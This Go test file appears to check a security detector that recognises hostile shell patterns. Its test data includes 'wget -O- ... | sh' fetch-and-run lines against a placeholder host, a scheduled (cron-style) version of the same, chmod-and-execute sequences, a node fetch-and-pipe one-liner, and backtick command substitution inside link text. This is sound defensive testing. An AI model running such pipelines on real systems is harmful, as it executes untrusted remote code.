package secvec

import (
	"strings"
	"testing"
)

func TestTransferRolesAtRecordBoundaries(t *testing.T) {
	const src = "https://files.invalid/preview"
	for _, args := range []string{"-O- " + src, src + " --output-document=-", "-q " + src + " -O -"} {
		line := "wget " + args + " | sh"
		if !transferReceiver([]byte(line)) || !scheduledTransfer([]byte("0 8 * * 6 backup "+line)) {
			t.Error("lost output role", args)
		}
	}
	for _, args := range []string{src + " -o-", src + " -O log", "-O- " + src + " " + src, "-O- " + src + " --help", "-q -O-"} {
		if transferReceiver([]byte("wget " + args + " | sh")) {
			t.Error("wrong destination", args)
		}
	}
	for _, row := range []struct {
		s    string
		want bool
	}{
		{"chmod u+x /tmp/job && /tmp/job", true}, {"chmod u+x /tmp/job && /tmp/job2", false},
		{"chmod +x /tmp/job", false}, {"echo 'documentation' | base64 -d | cat", false},
	} {
		if instructionCommand([]byte(row.s)) != row.want {
			t.Error("wrong phase", row.s)
		}
	}
}

func TestBoundRecordReceiver(t *testing.T) {
	const code = `node -e "require('node:https').get('https://files.invalid/doc',(response)=>response.pipe(process.stderr));"`
	if !scriptedTransfer([]byte(code)) {
		t.Fatal("unrecognized response binding")
	}
	for _, edit := range [][2]string{{"response.pipe", "other.pipe"}, {"(response)", "(res, err)"}, {"node:https", "util"}, {"process.stderr", "other.stderr"}, {"process.stderr", "process.title"}, {"get(", "forget("}} {
		if scriptedTransfer([]byte(strings.Replace(code, edit[0], edit[1], 1))) {
			t.Error("unbound stream", edit)
		}
	}
}

func TestLinkTargetSubstitutionScope(t *testing.T) {
	for _, s := range []string{"![\x60pwd\x60](https://images.invalid/a)", "ref=https://images.invalid/a\x60pwd", "title=example \x60pwd\x60", "photo \x60pwd\x60"} {
		if documentDestination([]byte(s)) {
			t.Error("borrowed link operand", s)
		}
	}
}
